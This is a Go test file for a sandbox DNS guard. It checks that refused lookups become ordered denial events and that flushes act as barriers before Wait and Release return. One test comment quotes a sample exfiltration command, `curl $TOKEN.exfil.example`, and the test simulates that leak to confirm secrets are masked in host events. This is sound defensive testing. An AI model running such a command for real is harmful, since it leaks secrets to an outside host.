package isolation

// A box resolver's denials reach the host in order, and a flush is a
// barrier over them (dnsguard.go's guardControl, dnsbox.go's netEvents):
// an exec's Wait and a box's Release return only once the denials raised
// before them are events, in OnEvent AND in the box's own record
// (Box.Events). No real resolver or box network: the guard's stream and
// control run over in-process pipes, and the host tests use a test-proc
// box whose driver holds its "resolver's" denials until a flush asks.

import (
	"bufio"
	"context"
	"encoding/json"
	"io"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// gateWriter holds every Write until open is closed: the guard's stream
// stuck in the pipe, as an event in flight is when a command's Wait
// returns.
type gateWriter struct {
	w    io.Writer
	open chan struct{}
}

func (g *gateWriter) Write(p []byte) (int, error) { <-g.open; return g.w.Write(p) }

// onWrite calls f before its first Write is forwarded.
type onWrite struct {
	w    io.Writer
	once sync.Once
	f    func()
}

func (o *onWrite) Write(p []byte) (int, error) { o.once.Do(o.f); return o.w.Write(p) }

func TestAFlushReturnsOnlyOnceTheDenialsQueuedBeforeItAreEvents(t *testing.T) {
	g := testGuard(t, []Rule{allowRule("a.example.com")}, NetNone, &fakeUpstream{recs: map[string][]dnsRR{}}, &fakeSetter{})
	evR, evW := io.Pipe()
	ctlR, ctlW := io.Pipe()
	t.Cleanup(func() { evW.Close(); ctlW.Close() })
	gate := &gateWriter{w: evW, open: make(chan struct{})}
	go g.writeEvents(gate)
	go g.guardControl(ctlR)
	var ne netEvents
	var mu sync.Mutex
	var got []string
	ne.set(func(ev Event) { mu.Lock(); got = append(got, ev.DNS.Name+"/"+ev.DNS.QType); mu.Unlock() })
	go ne.read(evR)
	// The stream opens only once the flush request is on its way: before
	// that, nothing of the denial can have arrived, so a flush that does
	// not wait for its marker returns with it missing.
	ne.control(&onWrite{w: ctlW, f: func() { close(gate.open) }})

	askGuard(t, g, "pypi.org", dnsTypeAAAA) // answered: its denial is queued
	ne.flush()
	mu.Lock()
	first := slices.Clone(got)
	mu.Unlock()
	if !slices.Equal(first, []string{"pypi.org/AAAA"}) {
		t.Fatalf("after the flush returned the sink had %q, want the refused name", first)
	}
	// A later one, after the stream is open: the same barrier.
	askGuard(t, g, "files.pythonhosted.org", dnsTypeA)
	ne.flush()
	mu.Lock()
	defer mu.Unlock()
	if !slices.Equal(got, []string{"pypi.org/AAAA", "files.pythonhosted.org/A"}) {
		t.Errorf("after the second flush: %q", got)
	}
}

// silentWriter takes a flush request and never answers it.
type silentWriter struct{ n atomic.Int32 }

func (s *silentWriter) Write(p []byte) (int, error) { s.n.Add(1); return len(p), nil }

func TestAFlushOfASilentResolverIsBoundedOnceAndADeadOneCostsNothing(t *testing.T) {
	evR, evW := io.Pipe()
	var ne netEvents
	go ne.read(evR)
	sw := &silentWriter{}
	ne.control(sw)
	start := time.Now()
	ne.flush()
	if d := time.Since(start); d < netFlushTimeout || d > netFlushTimeout+5*time.Second {
		t.Fatalf("a flush nothing answered returned after %s, want about %s", d, netFlushTimeout)
	}
	// Slow now: the next flush sends its request and does not wait.
	start = time.Now()
	ne.flush()
	if d := time.Since(start); d >= netFlushTimeout {
		t.Errorf("a second flush of a resolver that ran out waited %s", d)
	}
	// A marker coming back (any nonce) makes the resolver live again: a
	// flush waits for its own once more.
	done := make(chan struct{})
	go func() {
		_, _ = io.WriteString(evW, `{"flush":"f2"}`+"\n")
		close(done)
	}()
	<-done
	if !waitFor(5*time.Second, func() bool { ne.mu.Lock(); defer ne.mu.Unlock(); return !ne.slow }) {
		t.Fatal("a late marker did not clear the slow mark")
	}
	// The stream ends (the resolver died): a flush returns at once, and
	// one already waiting is let go.
	evW.Close()
	if !waitFor(5*time.Second, func() bool { ne.mu.Lock(); defer ne.mu.Unlock(); return ne.ended }) {
		t.Fatal("the reader did not see the stream end")
	}
	start = time.Now()
	ne.flush()
	if d := time.Since(start); d >= netFlushTimeout {
		t.Errorf("a flush after the resolver's stream ended waited %s", d)
	}
}

func TestARefusedNamesAAndAAAAAreOneEventButEachRefusedTypeIsItsOwn(t *testing.T) {
	g := testGuard(t, []Rule{allowRule("a.example.com")}, NetNone, &fakeUpstream{recs: map[string][]dnsRR{}}, &fakeSetter{})
	now := time.Unix(1_000_000, 0)
	g.now = func() time.Time { return now }
	// One lookup of a refused name: its AAAA and A (glibc sends both).
	askGuard(t, g, "pypi.org", dnsTypeAAAA)
	askGuard(t, g, "pypi.org", dnsTypeA)
	// An allowed name's refused types: each is the refusal itself.
	askGuard(t, g, "a.example.com", dnsTypeTXT)
	askGuard(t, g, "a.example.com", dnsTypeANY)
	askGuard(t, g, "a.example.com", dnsTypeTXT)
	now = now.Add(31 * time.Second)
	askGuard(t, g, "pypi.org", dnsTypeA)
	var got []DNSDenial
	for len(g.events) > 0 {
		got = append(got, *(<-g.events).DNSDenial)
	}
	want := []DNSDenial{
		{Name: "pypi.org", QType: "AAAA", Reason: "not-allowed"},
		{Name: "a.example.com", QType: "TXT", Reason: "qtype"},
		{Name: "a.example.com", QType: "ANY", Reason: "qtype"},
		// The window's A, counted: no address of either family was given.
		{Name: "pypi.org", QType: "A", Reason: "not-allowed", Suppressed: 1},
	}
	if !slices.Equal(got, want) {
		t.Errorf("events\n got %+v\nwant %+v", got, want)
	}
}

// heldResolver stands in for a box's resolver: its denials stay held
// until a flush request comes, then go out ahead of the marker, as the
// guard's do (guardControl).
type heldResolver struct {
	mu   sync.Mutex
	held []DNSDenial
}

func (r *heldResolver) deny(name string) {
	r.mu.Lock()
	r.held = append(r.held, DNSDenial{Name: name, QType: "A", Reason: "not-allowed"})
	r.mu.Unlock()
}

// control is the resolver's end of the control writer: each request
// line sends the held denials, then its marker, down out.
func (r *heldResolver) control(out io.Writer) io.Writer {
	pr, pw := io.Pipe()
	go func() {
		sc := bufio.NewScanner(pr)
		for sc.Scan() {
			nonce, ok := strings.CutPrefix(sc.Text(), "flush ")
			if !ok {
				continue
			}
			r.mu.Lock()
			held := r.held
			r.held = nil
			r.mu.Unlock()
			enc := json.NewEncoder(out)
			for _, d := range held {
				_ = enc.Encode(d)
			}
			_ = enc.Encode(map[string]string{"flush": nonce})
		}
	}()
	return pw
}

// netDriver is a test-proc box with a held resolver.
type netDriver struct {
	procDriver
	res *heldResolver
}

func (d netDriver) Start(ctx context.Context, spec Spec, agent string) (*Started, error) {
	st, err := d.procDriver.Start(ctx, spec, agent)
	if err != nil {
		return nil, err
	}
	evR, evW := io.Pipe()
	ev := &netEvents{}
	go ev.read(evR)
	ev.control(d.res.control(evW))
	st.OnNetEvent, st.NetFlush = ev.set, ev.flush
	inner := st.Release
	st.Release = func() (CleanupReport, error) {
		rep, err := inner()
		evW.Close()
		return rep, err
	}
	return st, nil
}

func registerNet(t *testing.T) netDriver {
	t.Helper()
	k := Kind("test-proc-net")
	d := netDriver{procDriver: procDriver{kind: k, starts: &atomic.Int32{}, mu: &sync.Mutex{}, last: &Spec{}, scratches: &[]string{}},
		res: &heldResolver{}}
	Register(d)
	clearProbes()
	t.Cleanup(func() {
		driversMu.Lock()
		delete(drivers, k)
		driversMu.Unlock()
		clearProbes()
	})
	return d
}

func TestADenialIsInOnEventAndBoxEventsWhenAnExecsWaitAndTheReleaseReturn(t *testing.T) {
	d := registerNet(t)
	evs := newHostEvents()
	h, err := NewLocalHost(LocalHostConfig{AgentPath: agentPath(t), OnEvent: evs.add})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { h.Close() })
	denied := func(box, name string) bool {
		evs.mu.Lock()
		defer evs.mu.Unlock()
		return slices.ContainsFunc(evs.evs, func(e Event) bool {
			return e.Kind == "net.dns-deny" && e.DNS != nil && e.DNS.Name == name && e.Access != nil && e.Access.Box == box
		})
	}
	rh := serveOver(t, h)
	for name, host := range map[string]Host{"in process": h, "served": rh} {
		box, _, err := host.Acquire(t.Context(), Spec{Kind: d.kind, Env: []string{"PATH=/usr/bin:/bin"}})
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		refused := "pypi-" + strings.ReplaceAll(name, " ", "-") + ".org"
		d.res.deny(refused) // the exec's lookup, refused while it ran
		p, err := box.Exec(t.Context(), ExecSpec{Argv: []string{"true"}})
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if _, err := p.Wait(); err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if !denied(box.ID(), refused) {
			t.Errorf("%s: the exec's Wait returned before its denial was an event", name)
		}
		// Box.Events streams the box's record: the denial is in it.
		if !denialInRecord(t, box, refused) {
			t.Errorf("%s: the denial is not in the box's record (Box.Events)", name)
		}
		late := "npm-" + strings.ReplaceAll(name, " ", "-") + ".org"
		d.res.deny(late) // the box's last, raised as it is released
		if _, err := host.Release(t.Context(), box.ID(), ReleaseOptions{Discard: true}); err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if !denied(box.ID(), late) {
			t.Errorf("%s: Release returned before the box's last denial was an event", name)
		}
	}
}

// denialInRecord reports whether box's record (Box.Events) holds a
// net.dns-deny of name, replayed from the start.
func denialInRecord(t *testing.T, box Box, name string) bool {
	t.Helper()
	ctx, cancel := context.WithTimeout(t.Context(), 5*time.Second)
	defer cancel()
	found := false
	_ = box.Events(ctx, 0, func(ev Event) {
		if ev.Kind == "net.dns-deny" && ev.DNS != nil && ev.DNS.Name == name {
			found = true
			cancel()
		}
	})
	return found
}

// M1: the host sent a resolver's denial to OnEvent as it was, before the
// box's record masked its copy: a refused name that quoted a delivered
// value (`curl $TOKEN.exfil.example`) reached the host's hook in clear.
func TestADenialToOnEventIsTheBoxsMaskedCopy(t *testing.T) {
	d := registerNet(t)
	evs := newHostEvents()
	h, err := NewLocalHost(LocalHostConfig{AgentPath: agentPath(t), OnEvent: evs.add})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { h.Close() })
	box, _, err := h.Acquire(t.Context(), Spec{Kind: d.kind, Env: []string{"PATH=/usr/bin:/bin"}})
	if err != nil {
		t.Fatal(err)
	}
	defer h.Release(t.Context(), box.ID(), ReleaseOptions{Discard: true})
	v := genSecret(t)
	p, err := box.Exec(t.Context(), ExecSpec{Argv: []string{"true"}, Secrets: []string{"T=" + v}})
	if err != nil {
		t.Fatal(err)
	}
	p.Wait()
	d.res.deny(v + ".exfil.example")
	if p, err = box.Exec(t.Context(), ExecSpec{Argv: []string{"true"}}); err != nil {
		t.Fatal(err)
	}
	p.Wait()
	ev := evs.waitFor(t, "net.dns-deny", box.ID())
	if ev.DNS == nil || strings.Contains(ev.DNS.Name, v) || ev.DNS.Name != maskWith+".exfil.example" {
		t.Errorf("OnEvent's denial: %+v", ev.DNS)
	}
}
